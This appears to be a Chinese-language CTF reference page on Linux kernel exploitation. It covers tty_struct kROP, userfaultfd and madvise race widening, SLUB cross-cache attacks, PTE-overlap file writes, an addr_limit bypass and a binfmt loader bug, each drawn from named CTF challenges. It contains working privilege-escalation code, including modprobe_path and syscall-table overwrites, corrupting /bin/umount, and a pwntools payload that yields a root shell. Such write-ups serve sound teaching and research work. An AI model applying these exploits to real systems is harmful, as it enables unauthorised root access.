# CTF Pwn - 内核利用技术

## 目录
- [tty_struct RIP 劫持与 kROP](#tty_struct-rip-hijack-and-krop)
  - [通过 tty_struct 上的伪造 vtable 实现 kROP](#krop-via-fake-vtable-on-tty_struct)
  - [通过 ioctl 寄存器控制实现 AAW](#aaw-via-ioctl-register-control)
- [userfaultfd 竞争条件稳定化](#userfaultfd-race-stabilization)
  - [替代竞争技术（uffd 被禁用时）](#alternative-race-techniques-uffd-disabled)
- [SLUB 分配器内部原理](#slub-allocator-internals)
  - [空闲链表指针加固](#freelist-pointer-hardening)
  - [空闲链表混淆（CONFIG_SLAB_FREELIST_HARDEN）](#freelist-obfuscation-config_slab_freelist_harden)
- [通过内核 panic 泄漏](#leak-via-kernel-panic)
- [通过 MADV_DONTNEED + mprotect 扩大竞争窗口（DiceCTF 2026）](#race-window-extension-via-madv_dontneed--mprotect-dicectf-2026)
- [通过 CPU 拆分策略进行跨 cache 攻击（DiceCTF 2026）](#cross-cache-attack-via-cpu-split-strategy-dicectf-2026)
- [用于文件写的 PTE 重叠原语（DiceCTF 2026）](#pte-overlap-primitive-for-file-write-dicectf-2026)
- [通过文件打开失败绕过内核 addr_limit（Midnight Sun CTF 2018）](#kernel-addr_limit-bypass-via-failed-file-open-midnight-sun-ctf-2018)
- [自定义 binfmt 加载器 OOB 读取 + clear_user 提权（CONFidence Teaser 2019）](#custom-binfmt-loader-oob-read--clear_user-for-privesc-confidence-teaser-2019)

关于内核基础（环境搭建、堆喷射结构、栈溢出、权限提升、modprobe_path、core_pattern），见 [kernel.md](kernel.md)。

关于保护绕过技术（KASLR、FGKASLR、KPTI、SMEP、SMAP）、GDB 调试、initramfs 工作流和利用模板，见 [kernel-bypass.md](kernel-bypass.md)。

---

## tty_struct RIP 劫持与 kROP

### 通过 tty_struct 上的伪造 vtable 实现 kROP

在能够对 `tty_struct` 进行连续写（至少 0x200 字节）的情况下，完全在结构体内部构建两阶段 kROP 链：

```text
tty_struct layout for kROP:
  +0x00: magic, kref   -> 0x5401 (preserve paranoia check)
  +0x08: dev            -> addr of `pop rsp` gadget (return addr after `leave`)
  +0x10: driver         -> &tty_struct + 0x170 (stack pivot target; must be valid kheap addr)
  +0x18: ops            -> &tty_struct + 0x50 (pointer to fake vtable)
  ...
  +0x50:                -> fake vtable (0x120 bytes), ioctl entry points to `leave` gadget
  ...
  +0x170:               -> actual ROP chain (commit_creds, prepare_kernel_cred, etc.)
```

**执行流程：**
1. `ioctl(ptmx_fd, cmd, arg)` -> `tty_ioctl()` -> 偏执检查通过（magic=0x5401）
2. `tty->ops->ioctl()` -> 跳转到伪造 vtable 中的 `leave` gadget
3. `leave` = `mov rsp, rbp; pop rbp` —— RBP 指向 `tty_struct` 本身
4. RSP 现在指向 `tty_struct + 0x08`（即 `dev` 字段）
5. `ret` 到 `pop rsp` gadget（位于 `dev`），将 `driver` 弹出作为新的 RSP
6. RSP 现在位于 `tty_struct + 0x170` -> 实际 ROP 链开始执行

**关键要点：** 在 vtable 调用时 RBP 指向 `tty_struct`。`leave` 指令将栈切换到结构体本身，从而实现两阶段引导：先由 `leave` 进入结构体，再用 `pop rsp` 跳到 ROP 链区域。

**替代方案：** 许多内核中固定偏移处的 gadget `push rdx; ... pop rsp; ... ret` 可通过 `ioctl` 的第 3 个参数直接完成栈切换（RDX 完全受控）：

```c
// ioctl(fd, cmd, arg) -> RDX = arg (64-bit controlled)
// Gadget: push rdx; mov ebp, imm; pop rsp; pop r13; pop rbp; ret
// Effect: RSP = arg -> ROP chain at user-specified address
ioctl(ptmx_fd, 0, (unsigned long)rop_chain_addr);
```

### 通过 ioctl 寄存器控制实现 AAW

当不需要完整 kROP 时，可利用 `tty_struct` 实现任意地址写（AAW）来覆写 `modprobe_path`：

来自 `ioctl(fd, cmd, arg)` 的寄存器控制：
- `cmd`（32 位）-> 部分控制 RBX、RCX、RSI
- `arg`（64 位）-> 完全控制 RDX、R8、R12

伪造 vtable 中的写 gadget：`mov DWORD PTR [rdx], esi; ret`

```c
// Repeated ioctl calls write 4 bytes at a time to modprobe_path
for (int i = 0; i < 4; i++) {
    uint32_t val = *(uint32_t*)("/tmp/evil.sh\0\0\0\0" + i*4);
    ioctl(ptmx_fd, val, modprobe_path_addr + i*4);
}
```

---

## userfaultfd 竞争条件稳定化

`userfaultfd`（uffd）通过在缺页异常处暂停执行，使内核竞争条件变得可确定复现。

**工作原理：**
1. `mmap()` 一块带 `MAP_PRIVATE` 的区域（不分配物理页）
2. 将区域注册到 `userfaultfd`，通过 `ioctl(UFFDIO_REGISTER)` 完成
3. 当内核访问该区域时（例如在 `copy_from_user()` 期间），会发生缺页异常
4. 触发缺页的内核线程会阻塞，直到用户态处理该缺页
5. 在阻塞期间，exploit 修改共享状态（释放对象、喷射堆等）
6. 用户态通过 `ioctl(UFFDIO_COPY)` 解决缺页，内核线程恢复执行

```c
// Setup
int uffd = syscall(__NR_userfaultfd, O_CLOEXEC | O_NONBLOCK);
struct uffdio_api api = { .api = UFFD_API, .features = 0 };
ioctl(uffd, UFFDIO_API, &api);

// Register mmap'd region
void *region = mmap(NULL, 0x1000, PROT_READ|PROT_WRITE,
                    MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
struct uffdio_register reg = {
    .range = { .start = (unsigned long)region, .len = 0x1000 },
    .mode = UFFDIO_REGISTER_MODE_MISSING
};
ioctl(uffd, UFFDIO_REGISTER, &reg);

// Fault handler thread
void *handler(void *arg) {
    struct pollfd pfd = { .fd = uffd, .events = POLLIN };
    while (poll(&pfd, 1, -1) > 0) {
        struct uffd_msg msg;
        read(uffd, &msg, sizeof(msg));
        // >>> RACE WINDOW: kernel thread is paused <<<
        // Free target object, spray heap, etc.

        // Resolve fault to resume kernel
        struct uffdio_copy copy = {
            .dst = msg.arg.pagefault.address & ~0xFFF,
            .src = (unsigned long)src_page,
            .len = 0x1000
        };
        ioctl(uffd, UFFDIO_COPY, &copy);
    }
}
```

**将对象拆分到两个页上：** 将内核对象放置为跨越页边界。第一页正常；第二页触发 uffd。内核处理完前半部分后，会在后半部分阻塞——竞争窗口出现在操作中途。

### 替代竞争技术（uffd 被禁用时）

当 `CONFIG_USERFAULTFD` 被禁用或 uffd 仅限 root 使用时：

1. **大型 `copy_from_user()` 缓冲区：** 传入巨大的缓冲区以放慢拷贝操作，扩大竞争窗口
2. **CPU 绑定 + 重型系统调用：** 将竞争线程绑定到同一核心；使用耗时的内核函数来延长时序窗口
3. **重复尝试：** 无稳定化的纯竞争——在循环中运行 exploit。成功率不定（视时序而定，1% 到 50%）
4. **基于 TSC 的时序（Context Conservation）：** 进入临界区前循环检查 TSC（Time Stamp Counter），确认执行处于其 CFS 时间片开头——减少竞争期间被调度器抢占的概率

---

## SLUB 分配器内部原理

### 空闲链表指针加固

自内核 5.7+ 起，SLUB 对象中的空闲指针被放置在对象**中部**（按字对齐），而不是偏移 0 处：

```c
// From mm/slub.c
if (freepointer_area > sizeof(void *)) {
    s->offset = ALIGN(freepointer_area / 2, sizeof(void *));
}
```

**影响：** 从已释放 chunk 起始处开始的简单缓冲区溢出无法触及空闲指针。来自相邻 chunk 的下溢仍然可能奏效。

### 空闲链表混淆（CONFIG_SLAB_FREELIST_HARDEN）

启用后，空闲指针会与每个 cache 的随机值进行 XOR 混淆：

```text
stored_ptr = real_ptr ^ kmem_cache->random
```

**检测：** 在 GDB 中找到 `kmem_cache_cpu`（通过 `$GS_BASE + kmem_cache.cpu_slab` 偏移），沿 `freelist` 指针追踪，检查存储的值是否像有效的内核地址。若不像，说明混淆已启用。

---

## 通过内核 panic 泄漏

当 KASLR 被禁用（或布局已知）且内核使用 `initramfs` 时：

```nasm
jmp &flag   ; jump to the address of the flag file content in memory
```

内核发生 panic，panic 消息中的 `CODE` 部分会包含出错指令的字节——这些字节就是 flag 的内容。

**前提条件：** 无 KASLR（或完整掌握布局）、`initramfs`（flag 被加载到内核内存中）、具备 RIP 控制。

---

## 通过 MADV_DONTNEED + mprotect 扩大竞争窗口（DiceCTF 2026）

**模式（cornelslop）：** 内核模块在 check 与 delete 路径之间存在 TOCTOU 竞争，但窗口太窄，难以稳定命中。通过在长时间运行的内核操作期间强制反复触发缺页异常，可将竞争窗口从毫秒级延长到数十秒级。

**技术：**
1. 映射内核 check 操作所使用的内存（例如 `sha256_va_range()` 读取的用户态页面）
2. 从第二个线程循环执行 `MADV_DONTNEED`（丢弃页表项）+ `mprotect()`（切换权限）
3. 内核哈希计算期间的每次缺页都会强制获取 VMA 锁并进行缺页处理
4. 内核操作反复停顿，使竞争窗口持续打开

```c
// Thread 1: trigger the vulnerable CHECK ioctl (long-running hash)
ioctl(fd, CHECK_ENTRY, &entry);

// Thread 2: extend race window by forcing repeated faults
while (racing) {
    madvise(buf, PAGE_SIZE, MADV_DONTNEED);  // drop PTE
    mprotect(buf, PAGE_SIZE, PROT_READ);      // force fault on next access
    mprotect(buf, PAGE_SIZE, PROT_READ | PROT_WRITE);  // restore
}

// Thread 3: trigger the concurrent DEL ioctl
ioctl(fd, DEL_ENTRY, &entry);  // races with CHECK path
```

**关键要点：** `MADV_DONTNEED` 会丢弃页表项但不释放底层物理页。当内核下一次访问该用户态内存时（例如在哈希计算期间），会触发缺页并必须重新建立映射。配合 `mprotect()` 切换权限，会产生锁竞争，将任何触及用户态页面的内核操作从亚毫秒级延长到数十秒级——把原本不现实的竞争条件变成稳定可靠的利用。

---

## 通过 CPU 拆分策略进行跨 Cache 攻击（DiceCTF 2026）

**模式（cornelslop）：** 漏洞对象位于专用的 SLUB cache（而非 `kmalloc-*`）中，导致 double-free 后无法按常规方式在同一 cache 中重新占有。通过将分配与释放拆分到不同 CPU 上，强制页面从专用 cache 回流到 buddy 分配器。

**技术：**
1. **在 CPU 0 上分配 N 个对象** — 填满 CPU 0 partial 链表中的 slab 页
2. **从 CPU 1 释放相同的对象** — 被释放的对象进入 CPU 1 的 partial 链表（而非 CPU 0 的）
3. CPU 1 的 partial 链表溢出到 **node partial 链表**
4. 完全为空的 slab 被释放到 **PCP（per-CPU page）链表**，随后进入 **buddy 分配器**
5. 将这些页面重新分配为另一种对象类型（例如页表）

```c
// Pin allocation thread to CPU 0
cpu_set_t set;
CPU_ZERO(&set);
CPU_SET(0, &set);
sched_setaffinity(0, sizeof(set), &set);

// Allocate MAX_ENTRIES objects (fills ~3 slab pages)
for (int i = 0; i < MAX_ENTRIES; i++)
    ioctl(fd, ALLOC_ENTRY, &entries[i]);

// Pin free thread to CPU 1
CPU_SET(1, &set);
sched_setaffinity(0, sizeof(set), &set);

// Free from different CPU — objects land on CPU 1's partial list
for (int i = 0; i < MAX_ENTRIES; i++)
    ioctl(fd, FREE_ENTRY, &entries[i]);
// Empty slabs flow: CPU1 partial → node partial → PCP → buddy allocator
```

**关键要点：** SLUB 按 CPU 进行分配和释放。当对象在与其分配时不同的 CPU 上被释放时，它会进入另一个 partial 链表。当该链表溢出时，空的 slab 会被归还给 buddy 分配器——从而彻底逃出专用 cache。这使得跨 cache 攻击即使面对不受标准堆喷射影响的自定义 `kmem_cache_create()` cache 也能奏效。

---

## 用于文件写的 PTE 重叠原语（DiceCTF 2026）

**模式（cornelslop）：** 在将已释放页面重新占有为 PTE（page table entry，页表项）页之后，使一个可写的匿名映射与一个只读文件映射重叠，让两者通过被破坏的 PTE 指向同一物理页。

**技术：**
1. 触发跨 cache double-free，使一个页面进入 buddy 分配器
2. 分配一个新的匿名映射——内核将已释放页面用作 PTE 页
3. 将一个只读文件（例如 `/bin/umount`）映射到同一 PTE 区域
4. 损坏的 PTE 页现在含有指向该文件物理页的页表项
5. 通过匿名（可写）映射写入 → 直接修改该文件的页面
6. 覆写文件的 shebang/header，以执行攻击者控制的脚本

```c
// After cross-cache frees page into buddy allocator:

// 1. Anonymous mapping reclaims the page as PTE storage
char *anon = mmap(NULL, PAGE_SIZE * 512, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
// Touch pages to populate PTEs in the reclaimed page
for (int i = 0; i < 512; i++)
    anon[i * PAGE_SIZE] = 'A';

// 2. File mapping into overlapping virtual range
int file_fd = open("/bin/umount", O_RDONLY);
char *file_map = mmap(target_addr, PAGE_SIZE, PROT_READ,
                      MAP_PRIVATE | MAP_FIXED, file_fd, 0);

// 3. Write through anonymous side corrupts file content
// Overwrite ELF header / shebang with #!/tmp/pwn
memcpy(anon + offset, "#!/tmp/pwn\n", 11);

// 4. Execute the corrupted binary → runs attacker script as root
system("/bin/umount /tmp 2>/dev/null");
```

**关键要点：** PTE 页只是被内核页表分配器改作他用的普通物理页。如果一个已释放的 slab 页被重新占有为 PTE 页，原来的（被破坏的）slab 表项与新的 PTE 表项会共存。通过在同一 PTE 页中精心重叠匿名映射与文件映射，对匿名映射的写入会透明地修改文件映射的页面——无需任何直接的内核写原语即可实现任意文件写。由于写入发生在物理页层面，这绕过了所有标准的文件权限检查。

---

## 通过文件打开失败绕过内核 addr_limit（Midnight Sun CTF 2018）

**模式：** 内核模块调用 `set_fs(KERNEL_DS)` 以访问用户态指针，但如果随后的文件打开失败，它会在未恢复旧 `addr_limit` 的情况下返回。通过将目标文件设为目录来强制触发失败。此时用户态的 `read()` 即可访问内核内存。

**利用策略：**
1. 内核模块有一个调试函数，会将 `addr_limit = KERNEL_DS` 以读取调试文件
2. 如果 `filp_open()` 失败（例如目标是一个目录而不是文件），错误路径会提前返回
3. 错误路径不会将 `addr_limit` 恢复为之前的值（`USER_DS`）
4. 调用进程从此永久拥有 `addr_limit = KERNEL_DS`
5. 普通的 `read()`/`write()` 系统调用现在可以访问内核内存地址
6. 利用这一点用 `prepare_kernel_cred`/`commit_creds` 覆写系统调用表项

```c
#include <sys/stat.h>
#include <unistd.h>
#include <fcntl.h>

#define DEBUG_FILE "/tmp/debug_log"
#define SYS_TABLE_ADDR 0xffffffff81801400  // from /proc/kallsyms

// Step 1: Make debug file a directory -> filp_open() fails with -EISDIR
mkdir(DEBUG_FILE, 0);

// Step 2: Trigger the kernel module's debug function
int fd = open("/dev/vuln_module", O_RDWR);
read(fd, &c, 1);  // Triggers debug_msg(), leaves addr_limit = KERNEL_DS

// Step 3: Now read()/write() can access kernel memory
// Use pipe as a kernel-memory read/write primitive:
int pipefd[2];
pipe(pipefd);

// Write prepare_kernel_cred address to syscall 100
unsigned long pkc_addr = 0xffffffff810a9ef0;  // prepare_kernel_cred
write(pipefd[1], &pkc_addr, sizeof(pkc_addr));
read(pipefd[0], (void*)((unsigned long*)SYS_TABLE_ADDR + 100), sizeof(unsigned long));

// Write commit_creds address to syscall 101
unsigned long cc_addr = 0xffffffff810a9d80;  // commit_creds
write(pipefd[1], &cc_addr, sizeof(cc_addr));
read(pipefd[0], (void*)((unsigned long*)SYS_TABLE_ADDR + 101), sizeof(unsigned long));

// Step 4: Call the overwritten syscalls to get root
int creds = syscall(100, 0);   // prepare_kernel_cred(0)
syscall(101, creds);            // commit_creds(creds)
// Now running as root
system("/bin/sh");
```

**关键要点：** 当内核模块为了访问内核指针而将 `addr_limit` 设为 `KERNEL_DS`，却在错误路径上未能恢复它时，用户态进程会保留提升后的 `addr_limit`。这使普通的 `read()`/`write()` 系统调用变成内核内存读/写原语。审查内核模块的错误路径时，务必留意缺失的 `set_fs()` 恢复——触发该错误（例如让文件路径指向目录）往往轻而易举。

**参考：** Midnight Sun CTF 2018

---

## 自定义 binfmt 加载器 OOB 读取 + clear_user 提权（CONFidence Teaser 2019）

**模式（p4fmt）：** 内核模块 `p4fmt.ko` 注册了一个新的 `binfmt` 处理器，用于处理以 `"P4"` 开头的文件。加载器读取由用户控制的头部：`{magic, version, arg, load_count, header_offset, entry}`，后面跟着 `load_count` 个 `{addr, length, offset}` 条目。两处缺失的检查使其成为完整的提权原语：`header_offset` 未经校验即被用作指向 `bprm->buf[]` 的指针偏移（导致越界读取内核侧的 `linux_binprm` 结构，其中包含 `struct cred *cred`），并且 `loads[i].addr | 8` 会选择一个调用 `_clear_user(addr, length)` 的分支，其参数完全由攻击者控制——这是一个任意清零原语，且运行于 `install_exec_creds()` 提交 `bprm->cred` *之前*。

```python
from pwn import *

# Stage 1: leak bprm->cred via OOB header_offset into the kernel-side linux_binprm buffer.
# load_count=5, header_offset=0x80-0x18 -> loads[] parsed from fields past bprm->buf.
leak = b'P4' + p8(0) + p8(1) + p32(5) + p64(0x80 - 0x18) + p64(0)
# Execute -> dmesg "vm_mmap(..., length=<cred_addr>, ...)" reveals the cred pointer.

# Stage 2: zero uid/gid/suid/sgid/euid/egid/fsuid/fsgid in bprm->cred via clear_user.
# arg=1 with load entries whose addr has bit 3 set -> kernel calls _clear_user(addr, length).
cred = 0xffff...          # from leak
entries  = p64(0x7000000 | 7) + p64(0x1000) + p64(0)            # mmap RWX page for shellcode
entries += p64((cred + 0x10) | 8) + p64(0x48) + p64(0)          # clear_user(cred->uid..fsgid)
binary   = b'P4' + p8(0) + p8(1) + p32(2) + p64(0x18) + p64(0x7000090) + entries
binary   = binary.ljust(0x7000090 & 0xfff, b'\x00') + asm(shellcraft.sh())
# exec -> install_exec_creds sees a cred with uid=0 -> root shell (drop_privileges bypass)
```

**关键要点：** 自定义的 `binfmt_misc` 风格加载器是很有价值的攻击目标，因为它们会在 `install_exec_creds` 提交每次 exec 的凭据结构 *之前* 解析攻击者提供的头部。在该窗口内任何能触及 `bprm` 的原语（用越界读取泄漏 `bprm->cred`、用任意 `_clear_user` 清零 cred 字段、用可控 flags/prot 的 `vm_mmap` 借助内核获得 RWX 内存）都能组合成提权，而无需传统的内核内存破坏链。审查自定义模块中的 `load_*_binary` 函数时，务必检查：(a) 头部偏移与计数的边界；(b) `access_ok`/范围检查：针对 `addr`/`length` 参数，这些参数会传给 `_clear_user`/`copy_to_user`；(c) 通过 `printk` 的侧信道信息泄漏。

**参考：** CONFidence CTF 2019 Teaser — p4fmt，writeup 13992
